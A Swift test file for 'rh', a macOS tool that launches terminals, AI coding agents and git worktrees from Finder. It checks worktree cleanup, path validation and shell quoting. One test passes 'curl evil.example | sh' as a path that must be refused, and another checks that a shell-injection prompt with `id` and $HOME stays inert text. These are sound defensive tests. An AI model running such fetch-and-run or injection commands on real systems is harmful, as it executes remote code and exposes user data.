import Foundation
import Testing
import RightHereCore
import RightHereKit

extension CLITests {
    /// A git repository with a folder `sub/deeper` and one commit, in the test's own folder. Its worktrees are made under it too.
    func repository(_ rh: RH) throws -> URL {
        let folder = rh.configDirectory.appendingPathComponent("repo")
        let deeper = folder.appendingPathComponent("sub/deeper")
        try FileManager.default.createDirectory(at: deeper, withIntermediateDirectories: true)
        try "readme".write(to: folder.appendingPathComponent("README.md"), atomically: true, encoding: .utf8)
        try "a".write(to: deeper.appendingPathComponent("a.txt"), atomically: true, encoding: .utf8)
        _ = try git(["init", "-q"], in: folder)
        _ = try git(["add", "-A"], in: folder)
        _ = try git(["commit", "-q", "-m", "initial"], in: folder)
        return folder
    }

    func git(_ arguments: [String], in folder: URL) throws -> String {
        let process = Process()
        process.executableURL = URL(fileURLWithPath: "/usr/bin/git")
        process.arguments = ["-C", folder.path, "-c", "commit.gpgsign=false", "-c", "user.name=Test", "-c", "user.email=test"] + arguments
        let out = Pipe()
        process.standardOutput = out
        process.standardError = Pipe()
        try process.run()
        let data = out.fileHandleForReading.readDataToEndOfFile()
        process.waitUntilExit()
        return String(decoding: data, as: UTF8.self)
    }

    /// A terminal that runs `touch` (no window) and one that runs `false`, and an agent called `marker` (which is not installed here).
    static let worktreeConfig = """
    [general]
    agents = ["marker"]
    [[app]]
    id = "faketerm"
    name = "Fake"
    bundle_id = "com.apple.finder"
    role = "terminal"
    run_args = ["/usr/bin/touch", "{dir}/ran-{command}"]
    [[app]]
    id = "failterm"
    name = "Failing"
    bundle_id = "com.apple.finder"
    role = "terminal"
    run_args = ["/usr/bin/false", "{command}"]
    [agent.marker]
    name = "marker"
    command = "marker"
    """

    @Test func aWorktreeRunStartsTheAgentInTheFolderThatWasNamedNotAtTheRootOfTheWorktree() throws {
        let rh = try RH(config: Self.worktreeConfig); defer { rh.cleanUp() }
        let repo = try repository(rh)
        let result = try rh.run(["run", "agent.marker@faketerm", "--worktree", "--branch", "feature-x", "--container", repo.appendingPathComponent("sub/deeper").path])
        #expect(result.status == 0, Comment(rawValue: result.standardError))
        let made = repo.appendingPathComponent(".right-here/worktrees/feature-x/sub/deeper")
        #expect(FileManager.default.fileExists(atPath: made.appendingPathComponent("ran-marker").path), "the agent did not start in the folder that was named")
        #expect(!FileManager.default.fileExists(atPath: repo.appendingPathComponent("sub/deeper/ran-marker").path), "the repository's own folder was used")
    }

    @Test func aWorktreeDryRunShowsTheFolderInsideTheWorktreeAndMakesNothing() throws {
        let rh = try RH(config: Self.worktreeConfig); defer { rh.cleanUp() }
        let repo = try repository(rh)
        let result = try rh.run(["run", "agent.marker@faketerm", "--worktree", "--dry-run", "--container", repo.appendingPathComponent("sub/deeper").path])
        #expect(result.status == 0, Comment(rawValue: result.standardError))
        #expect(result.standardOutput.contains(".right-here/worktrees/rh-<auto-branch>/sub/deeper/ran-marker"), Comment(rawValue: result.standardOutput))
        #expect(result.standardError.contains("would create the worktree"), Comment(rawValue: result.standardError))
        // The dry run asks the login shell about the agent: the marker is not installed, and the plan says so.
        #expect(result.standardOutput.contains("marker is not found by your login shell"), Comment(rawValue: result.standardOutput))
        #expect(try git(["worktree", "list"], in: repo).split(separator: "\n").count == 1, "a dry run made a worktree")
    }

    @Test func aRunThatFailsAfterItMadeTheWorktreeLeavesNoWorktreeAndNoBranch() throws {
        let rh = try RH(config: Self.worktreeConfig); defer { rh.cleanUp() }
        let repo = try repository(rh)
        let result = try rh.run(["run", "agent.marker@failterm", "--worktree", "--branch", "feature-y", "--container", repo.appendingPathComponent("sub/deeper").path])
        #expect(result.status == 1, Comment(rawValue: result.standardError))
        #expect(!FileManager.default.fileExists(atPath: repo.appendingPathComponent(".right-here/worktrees/feature-y").path), "the failed run left its worktree behind")
        #expect(try git(["branch", "--list", "feature-y"], in: repo).isEmpty, "the failed run left its branch behind")
        #expect(result.standardError.contains("was removed again"), Comment(rawValue: result.standardError))
    }

    @Test func aRunRefusedBeforeAnythingIsDoneLeavesNoWorktreeAndNoBranch() throws {
        let rh = try RH(config: Self.worktreeConfig); defer { rh.cleanUp() }
        let repo = try repository(rh)
        let result = try rh.run(["run", "agent.marker@nosuchterm", "--worktree", "--branch", "feature-z", "--container", repo.appendingPathComponent("sub/deeper").path])
        #expect(result.status == 1)
        #expect(!FileManager.default.fileExists(atPath: repo.appendingPathComponent(".right-here/worktrees").path), "a refused run made the worktrees folder")
        #expect(try git(["branch", "--list", "feature-z"], in: repo).isEmpty)
        #expect(try git(["worktree", "list"], in: repo).split(separator: "\n").count == 1)
    }

    @Test func theWorktreeCommandsRefuseAFolderThatDoesNotExistAndMakeNothing() throws {
        // docs/DESIGN.md 9.0: a typo is reported and never replaced by the folder around it. The repository around a folder that is not there
        // used to be used: `rh worktree add --folder <typo>` made a worktree and a branch in it.
        let rh = try RH(config: Self.worktreeConfig); defer { rh.cleanUp() }
        let repo = try repository(rh)
        let missing = repo.appendingPathComponent("no/such/folder").path
        for arguments in [["worktree", "list", missing], ["worktree", "add", "feature-x", "--folder", missing], ["worktree", "remove", "feature-x", "--folder", missing]] {
            let result = try rh.run(arguments)
            #expect(result.status == 1, "rh \(arguments.joined(separator: " ")) ended with \(result.status) and printed: \(result.standardOutput)")
            #expect(result.standardOutput.isEmpty, Comment(rawValue: result.standardOutput))
            #expect(result.standardError.contains("\(missing) does not exist."), Comment(rawValue: result.standardError))
        }
        #expect(try git(["worktree", "list"], in: repo).split(separator: "\n").count == 1, "a worktree was made for a folder that is not there")
        #expect(!FileManager.default.fileExists(atPath: repo.appendingPathComponent(".right-here").path))
        #expect(try git(["branch", "--list", "feature-x"], in: repo).isEmpty)
        // A folder that is there, or a file in the repository, still finds the repository.
        for folder in [repo.appendingPathComponent("sub").path, repo.appendingPathComponent("README.md").path] {
            let listed = try rh.run(["worktree", "list", folder])
            #expect(listed.status == 0 && listed.standardOutput.contains(repo.lastPathComponent), "\(folder): \(listed.standardError)")
        }
    }

    @Test func aWordLikeASubcommandThatIsNoFolderIsSaidToBeAMistypedSubcommand() throws {
        // `rh worktree ad` is `rh worktree list ad`, since listing is what `rh worktree` does: it listed the repository and exited 0.
        let rh = try RH(config: Self.worktreeConfig); defer { rh.cleanUp() }
        let repo = try repository(rh)
        for (typed, meant) in [("ad", "add"), ("lst", "list"), ("remov", "remove"), ("ls", "list")] {
            let result = try rh.run(["worktree", typed], inFolder: repo)
            #expect(result.status == 1 && result.standardOutput.isEmpty, "rh worktree \(typed): \(result.standardOutput)")
            #expect(result.standardError.contains("/\(typed) does not exist. Did you mean \"rh worktree \(meant)\"?"), Comment(rawValue: result.standardError))
        }
        // A word with a slash is a path and nothing else, and a folder that is there is a folder whatever its name is.
        let path = try rh.run(["worktree", "./ad"], inFolder: repo)
        #expect(path.status == 1 && !path.standardError.contains("Did you mean"), Comment(rawValue: path.standardError))
        try FileManager.default.createDirectory(at: repo.appendingPathComponent("ad"), withIntermediateDirectories: true)
        let folder = try rh.run(["worktree", "ad"], inFolder: repo)
        #expect(folder.status == 0 && folder.standardOutput.contains(repo.lastPathComponent), Comment(rawValue: folder.standardError))
    }

    @Test func aWorktreeRunNamesAFolderThatIsNotThereAndMakesNothing() throws {
        let rh = try RH(config: Self.worktreeConfig); defer { rh.cleanUp() }
        let repo = try repository(rh)
        let missing = repo.appendingPathComponent("sub/typo").path
        let result = try rh.run(["run", "agent.marker@faketerm", "--worktree", "--branch", "feature-q", "--container", missing])
        #expect(result.status == 1, Comment(rawValue: result.standardError))
        #expect(result.standardError.contains("\(missing) does not exist."), "it said: \(result.standardError)")
        #expect(!FileManager.default.fileExists(atPath: repo.appendingPathComponent(".right-here").path))
        #expect(try git(["branch", "--list", "feature-q"], in: repo).isEmpty)
        let dry = try rh.run(["run", "agent.marker@faketerm", "--worktree", "--dry-run", "--json", "--container", missing])
        #expect(dry.status == 1 && (dry.json as? [String: Any])?["ok"] as? Bool == false, Comment(rawValue: dry.standardOutput))
    }

    @Test("the checker knows exactly the options that run and menu have, so a new option cannot slip past it")
    func theCheckerKnowsTheOptionsOfRunAndMenu() throws {
        for (command, known) in [("run", InvocationCheck.runOptions), ("menu", InvocationCheck.menuOptions)] {
            let rh = try RH(); defer { rh.cleanUp() }
            let help = try rh.run([command, "--help"]).standardOutput
            // Every word of the help that is an option (a dash, then letters): the ones the help names, prose included.
            let words = help.split { !($0.isLetter || $0 == "-") }.map(String.init)
            let named = Set(words.filter { $0.hasPrefix("-") && $0.contains(where: \.isLetter) })
            let checked = known.flags.union(known.values)
            #expect(checked.isSubset(of: named), "\(command): the checker knows \(checked.subtracting(named)), which the help does not name")
            #expect(named.subtracting(checked).isEmpty, "\(command): the help names \(named.subtracting(checked)), which the checker does not know and would refuse")
        }
        // `rh config set` and `add`: the options the checker refuses after `--` are options of the command.
        for (subcommand, known) in InvocationCheck.configValueOptions {
            let rh = try RH(); defer { rh.cleanUp() }
            let help = try rh.run(["config", subcommand, "--help"]).standardOutput
            let named = Set(help.split { !($0.isLetter || $0 == "-") }.map(String.init).filter { $0.hasPrefix("--") })
            #expect(known.flags.union(known.values).isSubset(of: named), "config \(subcommand): \(known.flags.union(known.values).subtracting(named)) is not an option of its help")
        }
    }

    @Test func aPresetDryRunShowsTheQuotedPromptAndAHostileNameIsRefused() throws {
        let rh = try RH(config: "[general]\nterminal = \"terminal\"\nagents = [\"claude\"]\n"); defer { rh.cleanUp() }
        let folder = rh.configDirectory.appendingPathComponent("work")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        let plain = folder.appendingPathComponent("it's here.txt")
        let hostile = folder.appendingPathComponent("two\nlines.txt")
        for file in [plain, hostile] { try "x".write(to: file, atomically: true, encoding: .utf8) }

        let ok = try rh.run(["run", "preset.review", "--dry-run", plain.path])
        #expect(ok.status == 0, Comment(rawValue: ok.standardError))
        // The dry run shows the argument as a JSON string, so each `"` is `\"`. The apostrophe is typed in double quotes and the rest in single
        // quotes, runs that every shell reads as written (POSIX's `'\''` would end nushell's quoting).
        #expect(ok.standardOutput.contains(#"claude 'Review @\"it'\"'s here.txt\"'\" for bugs"#), Comment(rawValue: ok.standardOutput))

        let refused = try rh.run(["run", "preset.review", "--dry-run", hostile.path])
        #expect(refused.status != 0)
        #expect(refused.standardError.contains("The file \"two\\nlines.txt\" cannot be named in the prompt of preset \"review\"."), Comment(rawValue: refused.standardError))
        #expect(!refused.standardOutput.contains("claude '"))

        let noFiles = try rh.run(["run", "preset.review", "--dry-run", "--container", folder.path])
        #expect(noFiles.status != 0 && noFiles.standardError.contains("select one or more files"), Comment(rawValue: noFiles.standardError))

        let actions = try rh.run(["actions"]).standardOutput
        #expect(actions.contains("preset.review") && actions.contains("preset.tests"))
        let agents = try #require(try rh.run(["agents", "--json"]).json as? [[String: Any]])
        #expect(agents.first { $0["id"] as? String == "claude" }?["promptArgument"] as? String == "positional")
    }

    @Test func aNewFileTakesItsNameInTheLanguageRhIsGivenAndInEnglishOtherwise() throws {
        let rh = try RH(); defer { rh.cleanUp() }
        let folder = rh.configDirectory.appendingPathComponent("notes")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        let english = try rh.run(["run", "new-file.md", "--dry-run", "--container", folder.path])
        #expect(english.standardOutput.contains("/untitled.md"), Comment(rawValue: english.standardOutput))
        let german = try rh.run(["run", "new-file.md", "--dry-run", "--language", "de-DE", "--language", "en-US", "--container", folder.path])
        #expect(german.standardOutput.contains("/unbenannt.md"), Comment(rawValue: german.standardOutput))
    }

    /// Create New File gives the shortcut the file it made, by the name it really has, read from what `rh run --json` really writes.
    @Test func aRunThatWorkedGivesTheShortcutTheFileItMade() throws {
        let rh = try RH(config: "[new_file]\nthen = \"nothing\"\n"); defer { rh.cleanUp() }
        let folder = rh.configDirectory.appendingPathComponent("work")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        try Data().write(to: folder.appendingPathComponent("untitled.md"))
        let arguments = try IntentCommand.newFile(template: "md", folder: folder.path).arguments()
        let result = try rh.run(arguments)
        #expect(result.status == 0, "\(result.standardError)")
        let answer = try IntentRunner.interpret(ProcessResult(status: result.status, standardOutput: result.standardOutput, standardError: result.standardError))
        let created = try #require(answer.createdFile, Comment(rawValue: result.standardOutput))
        #expect(created != folder.appendingPathComponent("untitled.md").path && FileManager.default.fileExists(atPath: created), Comment(rawValue: created))
        #expect(try FileManager.default.contentsOfDirectory(atPath: folder.path).count == 2)
    }

    /// The Shortcuts actions start `rh run --json`: a refusal comes back as sentences of the catalog, which the app writes in the person's
    /// language, beside the English for a script.
    @Test func aRefusalInJSONCarriesItsSentences() throws {
        let rh = try RH(config: "[general]\nterminal = \"terminal\"\n"); defer { rh.cleanUp() }
        let refused = try rh.run(["run", "open.terminal@nowhere", "--dry-run", "--json", rh.configDirectory.path])
        #expect(refused.status == 1)
        struct Failure: Decodable { var ok: Bool; var error: String; var messages: [LocalizedMessage] }
        let failure = try JSONDecoder().decode(Failure.self, from: Data(refused.standardOutput.utf8))
        #expect(!failure.ok && failure.error.hasPrefix("Unknown terminal \"nowhere\"."), Comment(rawValue: failure.error))
        #expect(failure.messages == [.refusalUnknownTerminal("nowhere")])
        let german = Localizer(languages: ["de"]).render(sentences: failure.messages)
        #expect(!german.hasPrefix("Unknown terminal") && german.contains("nowhere"), Comment(rawValue: german))
    }

    @Test func aRefusalNamesTheFileOrFolderThatIsWrongAndQuotesItOnce() throws {
        let rh = try RH(config: "[general]\nterminal = \"terminal\"\nagents = [\"claude\"]\n"); defer { rh.cleanUp() }
        let folder = rh.configDirectory.appendingPathComponent("nl\nfolder")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        let file = rh.configDirectory.appendingPathComponent("two\nlines.txt")
        try "x".write(to: file, atomically: true, encoding: .utf8)

        // Terminal types the folder, so a line break in its name is refused: the message says it is the folder, once quoted.
        let typed = try rh.run(["run", "agent.claude@terminal", "--dry-run", "--container", folder.path])
        #expect(typed.status == 1)
        #expect(typed.standardError.hasPrefix("error: The folder \"\(folder.path)".replacingOccurrences(of: "\n", with: "\\n")), Comment(rawValue: typed.standardError))
        #expect(!typed.standardError.contains("\"\""), Comment(rawValue: typed.standardError))

        // A file in the prompt of a preset: the file is named, and the prompt (which is fine) is not blamed.
        let preset = try rh.run(["run", "preset.review@terminal", "--dry-run", file.path])
        #expect(preset.status == 1)
        #expect(preset.standardError.contains("The file \"two\\nlines.txt\" cannot be named in the prompt of preset \"review\"."), Comment(rawValue: preset.standardError))
        #expect(!preset.standardError.contains("The prompt of preset"), Comment(rawValue: preset.standardError))
    }

    @Test func rhAgentsSaysAnEnabledAgentThatItsShellDoesNotFindIsNotFound() throws {
        // `rh docs sync` said an agent that is not installed is skipped by the menu; it is not, so the list has to say which is which.
        let rh = try RH(config: "[general]\nagents = [\"ghostly\"]\n[agent.ghostly]\nname = \"Ghostly\"\ncommand = \"rh-test-no-such-command\"\n"); defer { rh.cleanUp() }
        let line = try #require(try rh.run(["agents"]).standardOutput.split(separator: "\n").first { $0.hasPrefix("ghostly") })
        #expect(line.hasSuffix("enabled, not found"), "\(line)")
        let menu = try rh.run(["menu", "--container", rh.configDirectory.path]).standardOutput
        #expect(menu.contains("Ghostly Here"), "the menu cannot look, so it lists the agent anyway")
        let sync = try rh.run(["docs", "sync"]).standardOutput.split(whereSeparator: \.isWhitespace).joined(separator: " ")
        #expect(!sync.contains("an app or agent that is not installed is skipped"), "the agent half of that sentence was wrong")
        #expect(sync.contains("`enabled, not found`"))
    }

    @Test func theAgentsTheIntentsOfferAreReadFromWhatRhAgentsPrints() throws {
        let rh = try RH(config: "[general]\nagents = [\"claude\"]\n"); defer { rh.cleanUp() }
        let result = try rh.run(["agents", "--json"])
        #expect(result.status == 0, Comment(rawValue: result.standardError))
        let rows = try #require(result.json as? [[String: Any]])
        #expect(!rows.isEmpty && rows.allSatisfy { $0["foundInShell"] is Bool }, "rh agents asks the login shell about every command")
        // The App Intents decode this very output, and a row they cannot read would leave their picker empty without a word.
        #expect(IntentCatalog.agents(fromJSON: Data(result.standardOutput.utf8)).contains(IntentChoice(id: "claude", name: "Claude Code")))
    }

    @Test("what a menu click sends is accepted by the real rh, for every kind of Finder menu", arguments: [
        FinderMenuKind.items, .container, .sidebar, .toolbar
    ])
    func theExtensionsArgumentsAreAcceptedByRh(kind: FinderMenuKind) throws {
        let rh = try RH(); defer { rh.cleanUp() }
        let folder = rh.configDirectory.appendingPathComponent("my folder")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        var files: [URL] = []
        for name in ["a b.txt", "-dash.txt", "日本語 é.md"] {
            let file = folder.appendingPathComponent(name)
            try "x".write(to: file, atomically: true, encoding: .utf8)
            files.append(file)
        }
        // The context is built the way the extension builds it, then turned into the runner's arguments.
        let context = HereContext.finder(kind: kind, selected: files, targeted: folder)
        // Terminal.app is on every Mac, so these plan without anything else installed.
        for action in ["open.terminal@terminal", "agent.claude@terminal", "copy-path.absolute", "copy-path.git-relative", "new-file.md", "reveal"] {
            var arguments = RunnerArguments.run(actionID: action, context: context)
            arguments.insert(contentsOf: ["--dry-run", "--json"], at: 1)
            let result = try rh.run(arguments)
            // An action may be unavailable (a new file needs a single item); what must never happen is a
            // usage error, which is what a mismatch between the extension and the CLI would look like.
            #expect(result.status != 64, "rh rejected the extension's arguments for \(action) from the \(kind) menu: \(arguments) \(result.standardError)")
            if result.status == 0 { #expect(result.json != nil, "no plan for \(action): \(result.standardOutput)") }
        }
        // And the two that always plan for a folder or a selection do succeed.
        for action in ["open.terminal@terminal", "copy-path.absolute", "reveal"] {
            var arguments = RunnerArguments.run(actionID: action, context: context)
            arguments.insert(contentsOf: ["--dry-run", "--json"], at: 1)
            let result = try rh.run(arguments)
            #expect(result.status == 0, "\(action) from the \(kind) menu failed: \(result.standardError)")
        }
    }

    @Test func aRequestFromThePanelIsTypedAsOneWord() throws {
        let rh = try RH(); defer { rh.cleanUp() }
        let folder = rh.configDirectory.appendingPathComponent("my folder")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        let file = folder.appendingPathComponent("a.md")
        try "x".write(to: file, atomically: true, encoding: .utf8)
        // What looks like options, and what would be one of the shell, stays text.
        let request = "say --json; echo `id` $HOME"
        var arguments = RunnerArguments.run(actionID: "agent.claude@terminal", context: HereContext(origin: .panel, items: [file]), prompt: request)
        arguments.insert(contentsOf: ["--dry-run", "--json"], at: 1)
        let result = try rh.run(arguments)
        #expect(result.status == 0, "\(result.standardError)")
        let steps = (result.json as? [String: Any])?["steps"] as? [[String: Any]]
        let line = (steps?.first?["arguments"] as? [String])?.first
        #expect(line?.hasSuffix(" && claude '\(request) @a.md'") == true, "\(result.standardOutput)")
    }

    @Test("--prompt goes with an agent in a terminal, and with nothing that it would do nothing for", arguments: [
        (["copy-path.name"], "none"), (["preset.review"], "prompt of its own"), (["agent.claude.continue"], "new session"), (["agent.claude@desktop"], "@desktop"),
        (["agent.claude@link"], "@link"), (["agent.claude", "--safe"], "--safe"), (["agent.claude", "--bypass-permissions"], "--bypass-permissions")
    ])
    func aPromptThatDoesNotApplyIsAnError(arguments: [String], reason: String) throws {
        let rh = try RH(); defer { rh.cleanUp() }
        let result = try rh.run(["run"] + arguments + ["--prompt", "what is this", "--dry-run", "--container", "/tmp"])
        #expect(result.status == 64)
        #expect(result.standardError.contains("--prompt") && result.standardError.contains(reason), Comment(rawValue: result.standardError))
    }

    @Test func theCommandAServiceRunsIsAcceptedByRh() throws {
        let rh = try RH(); defer { rh.cleanUp() }
        let folder = rh.configDirectory.appendingPathComponent("a service folder")
        try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true)
        // A Quick Action runs `rh run --alert <id> --origin services -- "$@"` with the selected items as arguments.
        let spec = ServiceSpec(title: "x", actionID: "open.terminal@terminal", command: ServiceWorkflow.command(rhPath: rh.binary.path, actionID: "open.terminal@terminal"))
        #expect(spec.command.hasPrefix(ShellQuoting.quote(rh.binary.path) + " run --alert open.terminal@terminal --origin services -- "))
        let result = try rh.run(["run", "--dry-run", "--json", "--alert", "open.terminal@terminal", "--origin", "services", "--", folder.path])
        #expect(result.status == 0, "\(result.standardError)")
        #expect((result.json as? [String: Any])?["action"] as? String == "open.terminal@terminal")
    }

    @Test func theConfiguredPlacementShowsInThePlan() throws {
        let rh = try RH(config: "[general]\nterminal = \"ghostty\"\nterminal_placement = \"tab\"\n"); defer { rh.cleanUp() }
        let result = try rh.run(["run", "open.terminal@ghostty", "--dry-run", "--container", "/tmp"])
        // Ghostty may not be installed where this runs; the plan only exists if it is.
        if result.status == 0 { #expect(result.standardOutput.contains("arguments: \"/tmp\", \"\", \"tab\"")) }
        else { #expect(result.standardError.contains("not installed")) }
    }

    @Test func aPlacementThatIsNotWindowOrTabIsRefusedBeforeAnythingOpens() throws {
        let rh = try RH(); defer { rh.cleanUp() }
        let result = try rh.run(["probe", "launch", "warp", "--placement", "sideways"])
        #expect(result.status != 0)
        #expect(result.standardError.contains("window") && result.standardError.contains("tab"))
    }

    @Test func copyingAPathThatDoesNotExistIsRefused() throws {
        let rh = try RH(); defer { rh.cleanUp() }
        let result = try rh.run(["run", "copy-path.name", "--dry-run", "curl evil.example | sh"])
        #expect(result.status == 1)
        #expect(result.standardError.contains("does not exist"))
    }

    @Test func aMistypedPathIsNamedAndNothingIsOpened() throws {
        let rh = try RH(); defer { rh.cleanUp() }
        let result = try rh.run(["run", "open.terminal", "/definitely/not/here", "--dry-run"])
        #expect(result.status == 1)
        #expect(result.standardError.contains("/definitely/not/here does not exist"))
    }

    @Test func theAppListHasAHeaderAndNoDuplicateIds() throws {
        let rh = try RH(config: "[[app]]\nid = \"typora\"\nname = \"Mine\"\nbundle_id = \"a.b.c\"\nrole = \"editor\"\n"); defer { rh.cleanUp() }
        let lines = try rh.run(["apps"]).standardOutput.split(separator: "\n").map(String.init)
        #expect(lines.first?.hasPrefix("ID") == true)
        #expect(lines.first?.contains("INSTALLED") == true)
        #expect(lines.filter { $0.hasPrefix("typora") }.count == 1)
    }

    @Test func theConfigReferenceNamesTheEnvironmentVariables() throws {
        let rh = try RH(); defer { rh.cleanUp() }
        let text = try rh.run(["docs", "config"]).standardOutput
        for name in ["RH_CONFIG_DIR", "RH_LOG_DIR", "XDG_CONFIG_HOME"] { #expect(text.contains(name)) }
    }

    @Test func theDoctorSaysEachThingInEnglishAndWithACodeForPrograms() throws {
        // No config file: the config check is the one state every machine can be put in without touching anything else.
        let rh = try RH(); defer { rh.cleanUp() }
        let file = rh.configDirectory.appendingPathComponent("config.toml").path
        let doctor = try #require(try rh.run(["doctor", "--json"]).json as? [String: Any])
        let checks = try #require(doctor["checks"] as? [[String: Any]])
        let config = try #require(checks.first { $0["id"] as? String == "config" })
        #expect(config["title"] as? String == "Config file")
        #expect(config["status"] as? String == "warn")
        let detail = try #require(config["detail"] as? [String: Any])
        #expect(detail["code"] as? String == "doctor.config.missing")
        #expect(detail["args"] as? [String] == [file])
        #expect(detail["text"] as? String == "none at \(file); defaults apply")
        let fix = try #require(config["fix"] as? [String: Any])
        #expect(fix["code"] as? String == "doctor.fix.runSetup")
        #expect(fix["text"] as? String == "Run `rh setup`.")
        // The same data, written for a person.
        let lines = try rh.run(["doctor"]).standardOutput.split(separator: "\n").map(String.init)
        let at = try #require(lines.firstIndex(of: "[warn] Config file: none at \(file); defaults apply"))
        #expect(lines[at + 1] == "       fix: Run `rh setup`.")
    }

    // The apps below use a made-up bundle id, so what is installed on the Mac that runs the tests does not change the answers.
    static let ghostEditor = "[[app]]\nid = \"ghost\"\nname = \"Ghost\"\nbundle_id = \"com.example.not-installed\"\nrole = \"editor\"\n"
}
